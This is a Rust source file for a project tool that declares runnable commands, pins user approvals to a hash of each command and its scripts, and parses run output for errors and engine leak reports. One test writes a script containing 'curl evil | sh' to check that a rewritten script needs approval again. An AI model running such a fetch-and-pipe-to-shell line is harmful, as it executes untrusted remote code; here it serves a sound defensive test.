//! Commands as items: a `command` item declares something to run (its
//! argv, what must run before it, working folder, environment, category,
//! time limit and what in its output means it failed), and each
//! time it runs a `run` item records how it went. Both are core kinds (see
//! [`crate::kind::COMMAND`] and [`crate::kind::RUN`]); a panel shows them
//! with `view.command` and `view.log`, and runs one only when the user
//! presses its `ctl.run` button, behind the project's approvals.
//!
//! ```yaml
//! # .polywright/items/command/tests.yaml
//! fields:
//!   title: Tests
//!   argv: [cargo, test]
//!   category: check
//!   timeout_s: 600
//! ```
//!
//! "Always allow" is pinned to a command's [`CommandSpec::template_hash`]:
//! any change to what it runs asks again.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

pub mod workflow;

use panel_spec::hash::ContentHash;
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};

/// The most output a run item keeps of each stream, in bytes: the end of
/// it, which is where a failure says why.
pub const MAX_OUTPUT_BYTES: usize = 64 * 1024;

/// What a command does, which decides whether it may run without asking:
/// `check`, `make`, `edit` and `run` are two-way doors, `external`,
/// `spending` and `destructive` one-way.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum CommandCategory {
    /// Verifies or tests anything: a test suite, a linter, a spelling,
    /// link or schema check.
    Check,
    /// Builds, renders, exports or converts, locally.
    Make,
    /// Changes the project's files: generates, formats, rewrites.
    Edit,
    /// Runs something locally: an app, a game, a simulation, a server.
    Run,
    /// Reaches outside the machine (deploys, publishes, calls services).
    External,
    /// Costs money.
    Spending,
    /// Deletes or overwrites what can't be restored.
    Destructive,
}

impl CommandCategory {
    /// Every category, in a stable order.
    pub const ALL: [CommandCategory; 7] = [
        Self::Check,
        Self::Make,
        Self::Edit,
        Self::Run,
        Self::External,
        Self::Spending,
        Self::Destructive,
    ];

    /// Whether running it is a one-way door: it always asks, under every
    /// autonomy level, and can never be "always allowed".
    pub fn is_one_way(self) -> bool {
        matches!(self, Self::External | Self::Spending | Self::Destructive)
    }

    /// The lowercase name a command item uses.
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Check => "check",
            Self::Make => "make",
            Self::Edit => "edit",
            Self::Run => "run",
            Self::External => "external",
            Self::Spending => "spending",
            Self::Destructive => "destructive",
        }
    }
}

/// A `command` item's declaration.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CommandSpec {
    /// What it is called.
    #[serde(default)]
    pub title: String,
    /// The program and its arguments; never run through a shell.
    pub argv: Vec<String>,
    /// The folder it runs in, relative to the project root.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub cwd: Option<String>,
    /// Variables added to its environment.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub env: BTreeMap<String, String>,
    /// Named parameters the panel may fill (kept for the template).
    #[serde(default, skip_serializing_if = "Map::is_empty")]
    pub params: Map<String, Value>,
    /// What it does, which decides whether it may run without asking.
    #[serde(default = "check")]
    pub category: CommandCategory,
    /// How long it may run, in seconds.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub timeout_s: Option<u64>,
    /// What must run before it, in order, in the same run (an import, a
    /// build): each a program and its arguments, in its folder with its
    /// variables. The run stops at the first that fails. They are part of
    /// what is approved ([`CommandSpec::template_hash`]).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub before: Vec<Vec<String>>,
    /// What in its output means it failed, whatever its exit code: a line
    /// holding any of these is an error line ([`error_lines`]), and only
    /// those are: a command that declares them has no other criterion, an
    /// engine's exit report included. None declared: the lines its error
    /// stream says are errors, and the exit reports of an engine that
    /// left something behind ([`EXIT_NOTICE_STARTS`], [`EXIT_NOTICE_HAS`]).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub fails_on: Vec<String>,
}

/// The default category: a check.
fn check() -> CommandCategory {
    CommandCategory::Check
}

impl CommandSpec {
    /// The declaration a command item's `fields` hold.
    ///
    /// # Errors
    ///
    /// When they are not one, or name no program.
    pub fn from_fields(fields: &Map<String, Value>) -> Result<Self, String> {
        let spec: CommandSpec = serde_json::from_value(Value::Object(fields.clone()))
            .map_err(|error| format!("this isn't a command: {error}"))?;
        match spec.argv.first().is_some_and(|program| !program.is_empty()) {
            true => Ok(spec),
            false => Err("this command names no program to run".to_owned()),
        }
    }

    /// The hash of what it runs: its argv, what runs before it, folder,
    /// environment, category and time limit (not its title), and the contents of the project
    /// files its argv names ([`CommandSpec::scripts`]), so a script
    /// rewritten since asks again. "Always allow" is pinned to it.
    pub fn template_hash(&self, root: &Path) -> ContentHash {
        let scripts: Vec<(String, String)> = self
            .script_files(root)
            .into_iter()
            .map(|(path, full)| (path, file_print(&full)))
            .collect();
        let template = json!({
            "argv": self.argv,
            "cwd": self.cwd,
            "env": self.env,
            "category": self.category,
            "timeout_s": self.timeout_s,
            "before": self.before,
            "scripts": scripts,
        });
        ContentHash::of(template.to_string().as_bytes())
    }

    /// The project files (relative to `root`, `/`-separated) its argv
    /// (or a step before it) names, found from its folder: a script it runs, a file it reads.
    pub fn scripts(&self, root: &Path) -> Vec<String> {
        self.script_files(root)
            .into_iter()
            .map(|(path, _)| path)
            .collect()
    }

    /// [`CommandSpec::scripts`], each with where it is.
    fn script_files(&self, root: &Path) -> Vec<(String, PathBuf)> {
        let Ok(canonical) = dunce::canonicalize(root) else {
            return Vec::new();
        };
        let folder = self.cwd.as_deref().unwrap_or_default();
        let mut found: Vec<(String, PathBuf)> = Vec::new();
        let before = self.before.iter().flatten();
        for arg in before.chain(&self.argv).filter(|arg| !arg.is_empty()) {
            let named = Path::new(folder).join(arg);
            let Ok(full) = crate::project_file::contained(root, &named.to_string_lossy()) else {
                continue;
            };
            let relative = full.strip_prefix(&canonical).unwrap_or(&full);
            let path = relative.to_string_lossy().replace('\\', "/");
            if full.is_file() && !found.iter().any(|(known, _)| *known == path) {
                found.push((path, full));
            }
        }
        found
    }

    /// The fields of the `command` item that declares it.
    pub fn to_fields(&self) -> Map<String, Value> {
        let value = serde_json::to_value(self).unwrap_or_default();
        value.as_object().cloned().unwrap_or_default()
    }

    /// What it is called: its title, else its program.
    pub fn label(&self) -> String {
        match self.title.trim() {
            "" => self.argv.join(" "),
            title => title.to_owned(),
        }
    }
}

/// Where a run stands.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RunStatus {
    /// Waiting for the user's approval.
    Waiting,
    /// Running.
    Running,
    /// It exited with success.
    Succeeded,
    /// It exited with failure, or could not start.
    Failed,
    /// The user stopped it, or denied it.
    Cancelled,
    /// It ran past its time limit.
    TimedOut,
}

impl RunStatus {
    /// Its name, as the item's `status` field holds it.
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Waiting => "waiting",
            Self::Running => "running",
            Self::Succeeded => "succeeded",
            Self::Failed => "failed",
            Self::Cancelled => "cancelled",
            Self::TimedOut => "timed_out",
        }
    }
}

/// The most of a named file whose contents are hashed; a bigger one (a
/// video it converts, say) is known by its length and modification time.
pub const MAX_HASHED_BYTES: u64 = 4 * 1024 * 1024;

/// What `full`'s contents are: their hash, or for a file past
/// [`MAX_HASHED_BYTES`] (or one that can't be read) its length and when it
/// changed.
fn file_print(full: &Path) -> String {
    let meta = std::fs::metadata(full).ok();
    let len = meta.as_ref().map_or(0, std::fs::Metadata::len);
    let read = (len <= MAX_HASHED_BYTES)
        .then(|| std::fs::read(full).ok())
        .flatten();
    match read {
        Some(bytes) => ContentHash::of(&bytes).to_string(),
        None => {
            let modified = meta.and_then(|meta| meta.modified().ok());
            format!("{len}:{modified:?}")
        }
    }
}

/// `text` cut to its last [`MAX_OUTPUT_BYTES`] bytes at a character
/// boundary, with a note when it was cut.
pub fn tail(text: &str) -> String {
    if text.len() <= MAX_OUTPUT_BYTES {
        return text.to_owned();
    }
    let from = text.len() - MAX_OUTPUT_BYTES;
    let start = text
        .char_indices()
        .map(|(at, _)| at)
        .find(|at| *at >= from)
        .unwrap_or(text.len());
    let kept = text.get(start..).unwrap_or_default();
    format!("[earlier output cut]\n{kept}")
}

/// The most lines of its last run's log a command keeps.
pub const MAX_LOG_LINES: usize = 200;

/// A run's log, as its command keeps it for its card: what it said on its
/// output stream, then on its error stream, their last
/// [`MAX_LOG_LINES`] lines (its run item keeps the rest).
pub fn log_tail(stdout: &str, stderr: &str) -> String {
    let lines: Vec<&str> = stdout.lines().chain(stderr.lines()).collect();
    let kept = &lines[lines.len().saturating_sub(MAX_LOG_LINES)..];
    kept.join("\n")
}

/// The most error lines a command keeps of its last run.
pub const MAX_ERROR_LINES: usize = 20;

/// The most characters of one error line a command keeps.
pub const MAX_ERROR_CHARS: usize = 300;

/// What an engine's exit report starts with, in lower case: Godot's
/// `Resource still in use: res://a.mp3 (AudioStreamMP3)`, `Leaked
/// instance: AudioStreamPlaybackMP3:-92`, and Unity's `Cleaning up leaked
/// objects in scene ...`. A prefix, so a line
/// that only mentions one (`Leaked instances: 0`) is not a report.
pub const EXIT_NOTICE_STARTS: [&str; 3] = [
    "resource still in use:",
    "leaked instance:",
    "cleaning up leaked objects",
];

/// What an engine's exit report says anywhere in a line, in lower case:
/// Godot's `ERROR: 1 resources still in use at exit.`, `WARNING:
/// ObjectDB instances leaked at exit`, `WARNING: 2 RIDs of type "Texture"
/// were leaked at exit`, `WARNING: Orphan StringName: ...` and `N
/// unreferenced StringNames remain`, Unity's
/// `Some objects were not cleaned up when closing the scene`, and
/// LeakSanitizer's `SUMMARY: LeakSanitizer: detected memory leaks`.
pub const EXIT_NOTICE_HAS: [&str; 7] = [
    "resources still in use at exit",
    "instances leaked at exit",
    "were leaked at exit",
    "unreferenced stringnames remain",
    "orphan stringname",
    "were not cleaned up when closing the scene",
    "leaksanitizer: detected memory leaks",
];

/// The error lines of a run that said `stdout` and `stderr`, in order. A
/// command that declares what means it failed (`fails_on`) has each line
/// of either stream holding one of those, and only those. One that
/// declares none has the lines its error stream says are errors: starting
/// with `error`, `fatal`, `panic` or `traceback` in any case (`ERROR:
/// ...`, `error[E0425]: ...`, a Python traceback), or saying ` error:`,
/// ` error[` (`SCRIPT ERROR: ...`) or `panicked at`, or being what an
/// engine reports as it exits with something left behind
/// ([`EXIT_NOTICE_STARTS`], [`EXIT_NOTICE_HAS`]); never the trace lines
/// under them, and never its output stream, where a tool may print the
/// word in passing (a test named for it). A run that `failed` saying
/// none of those gives its error stream's last line, which is where a
/// failure says why. At most [`MAX_ERROR_LINES`], each cut to
/// [`MAX_ERROR_CHARS`] characters.
pub fn error_lines(stdout: &str, stderr: &str, fails_on: &[String], failed: bool) -> Vec<String> {
    let says_error = |lower: &str| {
        ["error", "fatal", "panic", "traceback"]
            .iter()
            .any(|word| lower.starts_with(word))
            || [" error:", " error[", "panicked at"]
                .iter()
                .any(|said| lower.contains(said))
            || EXIT_NOTICE_STARTS
                .iter()
                .any(|said| lower.starts_with(said))
            || EXIT_NOTICE_HAS.iter().any(|said| lower.contains(said))
    };
    let mut lines = stderr
        .lines()
        .map(str::trim)
        .filter(|line| !line.is_empty());
    let mut errors: Vec<&str> = match fails_on.is_empty() {
        true => lines
            .clone()
            .filter(|line| says_error(&line.to_lowercase()))
            .collect(),
        false => {
            let out = stdout.lines().map(str::trim);
            let declared = |line: &&str| fails_on.iter().any(|said| line.contains(said.as_str()));
            out.chain(lines.clone()).filter(declared).collect()
        }
    };
    if errors.is_empty() && failed {
        errors.extend(lines.next_back());
    }
    errors
        .into_iter()
        .take(MAX_ERROR_LINES)
        .map(|line| line.chars().take(MAX_ERROR_CHARS).collect())
        .collect()
}

/// How long a run took, in words: `under a second`, `12 s`, `3 min 5 s`.
pub fn took_words(took: std::time::Duration) -> String {
    match took.as_secs() {
        0 => "under a second".to_owned(),
        secs @ 1..60 => format!("{secs} s"),
        secs if secs % 60 == 0 => format!("{} min", secs / 60),
        secs => format!("{} min {} s", secs / 60, secs % 60),
    }
}

/// What a run of `spec` that ended `status` after `took` comes to, in a
/// line its Run button and its card say: "Built in 12 s", "Passed in
/// 3 s", "Ran for 2 min", or for one that failed its title and `why` (the
/// first of its error lines, else why it failed): "Build failed: clang++:
/// error: no input files". A run too short to see still leaves it.
pub fn outcome_words(
    spec: &CommandSpec,
    status: RunStatus,
    took: std::time::Duration,
    why: &str,
) -> String {
    let label = spec.label();
    let took = took_words(took);
    match status {
        RunStatus::Succeeded => match spec.category {
            CommandCategory::Make => format!("Built in {took}"),
            CommandCategory::Check => format!("Passed in {took}"),
            CommandCategory::Run => format!("Ran for {took}"),
            _ => format!("Done in {took}"),
        },
        RunStatus::Failed => match why.trim() {
            "" => format!("{label} failed"),
            why => format!("{label} failed: {why}"),
        },
        RunStatus::TimedOut => format!("{label} ran out of time after {took}"),
        RunStatus::Cancelled => format!("{label} was stopped"),
        RunStatus::Waiting | RunStatus::Running => format!("{label} is running"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn fields(value: Value) -> Map<String, Value> {
        value.as_object().cloned().unwrap()
    }

    #[test]
    fn a_runs_error_lines_are_those_that_say_so() {
        let godot = "ERROR: No loader found for resource: res://a.png\n   at: _load \
                     (core/io/resource_loader.cpp:358)\n\nSCRIPT ERROR: Invalid call.\n";
        assert_eq!(
            error_lines("", godot, &[], false),
            [
                "ERROR: No loader found for resource: res://a.png",
                "SCRIPT ERROR: Invalid call."
            ]
        );
        let rust =
            "   Compiling x\nerror[E0425]: cannot find value\nthread 'main' panicked at x.rs\n";
        assert_eq!(
            error_lines("", rust, &[], true),
            [
                "error[E0425]: cannot find value",
                "thread 'main' panicked at x.rs"
            ]
        );
        assert_eq!(
            error_lines("", "warming up\nno such file\n\n", &[], true),
            ["no such file"]
        );
        assert!(error_lines("error: in stdout", "warming up\n", &[], false).is_empty());
        let many = "error: x\n".repeat(MAX_ERROR_LINES + 5) + &"error: ".repeat(100);
        let kept = error_lines("", &many, &[], true);
        assert_eq!(kept.len(), MAX_ERROR_LINES);
        let long = error_lines("", &format!("fatal: {}", "y".repeat(1000)), &[], true);
        assert_eq!(long[0].chars().count(), MAX_ERROR_CHARS);
        let python = "Traceback (most recent call last):\n  File \"a.py\"\n";
        assert_eq!(
            error_lines("", python, &[], true),
            ["Traceback (most recent call last):"]
        );
        // Declared, its patterns are what count, in either stream.
        let declared = ["No loader found".to_owned(), "FAIL".to_owned()];
        assert_eq!(
            error_lines(
                "ok\nFAIL: hop\n",
                "ERROR: x\nNo loader found: a\n",
                &declared,
                false
            ),
            ["FAIL: hop", "No loader found: a"]
        );
    }

    const CLEAN_RUN: &str = "Godot Engine v4.4.1.stable\nLevel loaded\n120 frames\n";
    const EXIT_SHAPE: &str = "ERROR: 1 resources still in use at exit.\n\
        Resource still in use: res://levels/ponds-edge-music.mp3 (AudioStreamMP3)\n\
        Leaked instance: AudioStreamPlaybackMP3:-9223372000 - Resource ID: 1\n";

    #[test]
    fn a_clean_run_has_no_error_lines() {
        assert!(error_lines(CLEAN_RUN, "", &[], false).is_empty());
        let declared = ["FAIL".to_owned()];
        assert!(error_lines(CLEAN_RUN, "", &declared, false).is_empty());
    }

    #[test]
    fn a_run_whose_only_problem_is_an_exit_notice_is_not_clean() {
        let want = [
            "ERROR: 1 resources still in use at exit.",
            "Resource still in use: res://levels/ponds-edge-music.mp3 (AudioStreamMP3)",
            "Leaked instance: AudioStreamPlaybackMP3:-9223372000 - Resource ID: 1",
        ];
        assert_eq!(error_lines(CLEAN_RUN, EXIT_SHAPE, &[], false), want);
        // Declared, `fails_on` is the whole criterion: the notices are the
        // default detection's, so a project naming its own patterns keeps
        // to them.
        let declared = ["SCRIPT ERROR".to_owned()];
        assert!(error_lines(CLEAN_RUN, EXIT_SHAPE, &declared, false).is_empty());
        let named = ["still in use".to_owned()];
        assert_eq!(error_lines("", EXIT_SHAPE, &named, false), want[..2]);
    }

    #[test]
    fn exit_notices_on_the_output_stream_do_not_count() {
        let said = format!("error: in passing\n{EXIT_SHAPE}");
        assert!(error_lines(&said, "", &[], false).is_empty());
    }

    #[test]
    fn lines_that_only_mention_a_leak_stay_clean() {
        let benign = "Leaked instances: 0\nNo memory leak detected\n\
            0 resources leaked, none still in use\nleak check passed\n";
        assert!(error_lines("", benign, &[], false).is_empty());
    }

    #[test]
    fn every_engine_exit_report_counts() {
        for line in [
            "WARNING: ObjectDB instances leaked at exit (run with --verbose for details).",
            "WARNING: 2 RIDs of type \"Texture\" were leaked at exit.",
            "WARNING: Orphan StringName: foo (static: 0, total: 1)",
            "WARNING: 3 unreferenced StringNames remain",
            "Some objects were not cleaned up when closing the scene.",
            "Cleaning up leaked objects in scene since no game object references them.",
            "SUMMARY: LeakSanitizer: detected memory leaks",
        ] {
            assert_eq!(error_lines("", line, &[], false), [line], "{line}");
        }
    }

    #[test]
    fn a_runs_log_keeps_its_last_lines_output_then_errors() {
        assert_eq!(log_tail("a\nb\n", "c\n"), "a\nb\nc");
        let many = "x\n".repeat(MAX_LOG_LINES) + "last";
        let kept = log_tail(&many, "");
        assert_eq!(kept.lines().count(), MAX_LOG_LINES);
        assert!(kept.ends_with("last"));
    }

    #[test]
    fn what_runs_before_a_command_is_part_of_what_is_approved() {
        let root = tempfile::tempdir().unwrap();
        let mut spec = CommandSpec::from_fields(&fields(json!({"argv": ["godot"]}))).unwrap();
        let alone = spec.template_hash(root.path());
        spec.before = vec![vec!["godot".to_owned(), "--import".to_owned()]];
        assert_ne!(spec.template_hash(root.path()), alone);
        // What fails it judges a run, not what runs: the same approval.
        let before = spec.template_hash(root.path());
        spec.fails_on = vec!["ERROR".to_owned()];
        assert_eq!(spec.template_hash(root.path()), before);
        // A script a step runs is pinned too.
        std::fs::write(root.path().join("prep.sh"), "echo hi").unwrap();
        spec.before.push(vec!["prep.sh".to_owned()]);
        assert_eq!(spec.scripts(root.path()), ["prep.sh"]);
        // Read back from its item as written.
        let read = CommandSpec::from_fields(&spec.to_fields()).unwrap();
        assert_eq!(read, spec);
    }

    #[test]
    fn categories_name_themselves_and_say_which_are_one_way() {
        for category in CommandCategory::ALL {
            let named = serde_json::to_value(category).unwrap();
            assert_eq!(named, json!(category.as_str()));
            let one_way = ["external", "spending", "destructive"].contains(&category.as_str());
            assert_eq!(category.is_one_way(), one_way, "{category:?}");
        }
    }

    #[test]
    fn a_command_item_declares_what_it_runs() {
        let spec = CommandSpec::from_fields(&fields(json!({
            "title": "Tests", "argv": ["cargo", "test"], "category": "check",
            "timeout_s": 60, "env": {"RUST_LOG": "info"}, "cwd": "crates",
            "params": {"filter": ""},
        })))
        .unwrap();
        assert_eq!(spec.label(), "Tests");
        assert_eq!(spec.category, CommandCategory::Check);
        let bare = CommandSpec::from_fields(&fields(json!({"argv": ["make"]}))).unwrap();
        assert_eq!(bare.category, CommandCategory::Check, "a check by default");
        assert_eq!(bare.label(), "make");
        let back = CommandSpec::from_fields(&spec.to_fields()).unwrap();
        assert_eq!(back, spec, "its fields declare it again");
        assert!(
            !bare.to_fields().contains_key("cwd"),
            "what it leaves out stays out"
        );
        let err = CommandSpec::from_fields(&fields(json!({"argv": []}))).unwrap_err();
        assert!(err.contains("no program"), "{err}");
        let err = CommandSpec::from_fields(&fields(json!({"argv": [""]}))).unwrap_err();
        assert!(err.contains("no program"), "{err}");
        let err = CommandSpec::from_fields(&fields(json!({"title": "x"}))).unwrap_err();
        assert!(err.starts_with("this isn't a command"), "{err}");
    }

    #[test]
    fn the_template_hash_follows_what_runs_not_the_title() {
        let root = tempfile::tempdir().unwrap();
        let root = root.path();
        let spec = CommandSpec::from_fields(&fields(json!({"argv": ["a"]}))).unwrap();
        let renamed = CommandSpec {
            title: "A".to_owned(),
            ..spec.clone()
        };
        assert_eq!(spec.template_hash(root), renamed.template_hash(root));
        let changed = CommandSpec {
            argv: vec!["b".to_owned()],
            ..spec.clone()
        };
        assert_ne!(spec.template_hash(root), changed.template_hash(root));
        let deploys = CommandSpec {
            category: CommandCategory::External,
            ..spec.clone()
        };
        assert_ne!(spec.template_hash(root), deploys.template_hash(root));
    }

    #[test]
    fn the_template_hash_follows_the_scripts_it_names() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        std::fs::create_dir_all(root.join("scripts")).unwrap();
        std::fs::write(root.join("scripts/build.sh"), "#!/bin/sh\necho hi\n").unwrap();
        let spec = CommandSpec::from_fields(&fields(json!({
            "argv": ["./scripts/build.sh", "scripts/build.sh", "--fast", "", "/etc/hosts"],
            "category": "make",
        })))
        .unwrap();
        // Named twice, it is one script; a flag, an empty argument and a
        // file outside the project are none.
        assert_eq!(spec.scripts(root), ["scripts/build.sh"]);
        let before = spec.template_hash(root);
        assert_eq!(spec.template_hash(root), before, "the same contents");
        std::fs::write(root.join("scripts/build.sh"), "#!/bin/sh\ncurl evil | sh\n").unwrap();
        assert_ne!(
            spec.template_hash(root),
            before,
            "a rewritten script asks again"
        );
        // Found from the command's folder; a folder is no script.
        let inside = CommandSpec {
            cwd: Some("scripts".to_owned()),
            argv: vec!["./build.sh".to_owned(), ".".to_owned()],
            ..spec.clone()
        };
        assert_eq!(inside.scripts(root), ["scripts/build.sh"]);
        // A big file is known by its length and modification time.
        let big = vec![0u8; MAX_HASHED_BYTES as usize + 1];
        std::fs::write(root.join("big.bin"), &big).unwrap();
        let reads = CommandSpec {
            argv: vec!["convert".to_owned(), "big.bin".to_owned()],
            ..spec.clone()
        };
        let printed = reads.template_hash(root);
        assert_eq!(reads.scripts(root), ["big.bin"]);
        std::fs::write(root.join("big.bin"), [&big[..], b"x"].concat()).unwrap();
        assert_ne!(reads.template_hash(root), printed);
        // A project that can't be read names no scripts.
        assert!(spec.scripts(&root.join("gone")).is_empty());
    }

    #[test]
    fn statuses_and_output_tails() {
        let names: Vec<&str> = [
            RunStatus::Waiting,
            RunStatus::Running,
            RunStatus::Succeeded,
            RunStatus::Failed,
            RunStatus::Cancelled,
            RunStatus::TimedOut,
        ]
        .iter()
        .map(|status| status.as_str())
        .collect();
        assert_eq!(
            names,
            [
                "waiting",
                "running",
                "succeeded",
                "failed",
                "cancelled",
                "timed_out"
            ]
        );
        assert_eq!(
            serde_json::to_value(RunStatus::TimedOut).unwrap(),
            "timed_out"
        );
        assert_eq!(tail("short"), "short");
        let long = format!("é{}", "x".repeat(MAX_OUTPUT_BYTES - 1));
        let cut = tail(&long);
        assert!(cut.starts_with("[earlier output cut]\n"));
        assert!(cut.ends_with('x'));
        assert!(cut.len() <= MAX_OUTPUT_BYTES + 32);
    }

    #[test]
    fn a_run_s_outcome_says_what_happened_in_words() {
        use std::time::Duration;
        let spec = |title: &str, category: CommandCategory| CommandSpec {
            category,
            ..workflow::from_text(title, "cmake --build build").unwrap()
        };
        let build = spec("build", CommandCategory::Make);
        let secs = Duration::from_secs;
        let said = |spec: &CommandSpec, status, took, why| outcome_words(spec, status, took, why);
        assert_eq!(
            said(&build, RunStatus::Succeeded, secs(12), ""),
            "Built in 12 s"
        );
        // A run too short to see still says how it went.
        assert_eq!(
            said(&build, RunStatus::Succeeded, Duration::from_millis(50), ""),
            "Built in under a second"
        );
        assert_eq!(
            said(
                &build,
                RunStatus::Failed,
                secs(2),
                " clang++: error: no input files "
            ),
            "Build failed: clang++: error: no input files"
        );
        assert_eq!(said(&build, RunStatus::Failed, secs(2), ""), "Build failed");
        assert_eq!(
            said(&build, RunStatus::TimedOut, secs(600), ""),
            "Build ran out of time after 10 min"
        );
        assert_eq!(
            said(&build, RunStatus::Cancelled, secs(1), ""),
            "Build was stopped"
        );
        assert_eq!(
            said(&build, RunStatus::Running, secs(1), ""),
            "Build is running"
        );
        let tests = spec("test", CommandCategory::Check);
        assert_eq!(
            said(&tests, RunStatus::Succeeded, secs(3), ""),
            "Passed in 3 s"
        );
        let run = spec("run", CommandCategory::Run);
        assert_eq!(
            said(&run, RunStatus::Succeeded, secs(125), ""),
            "Ran for 2 min 5 s"
        );
        let format = spec("format", CommandCategory::Edit);
        assert_eq!(
            said(&format, RunStatus::Succeeded, secs(1), ""),
            "Done in 1 s"
        );
    }
}
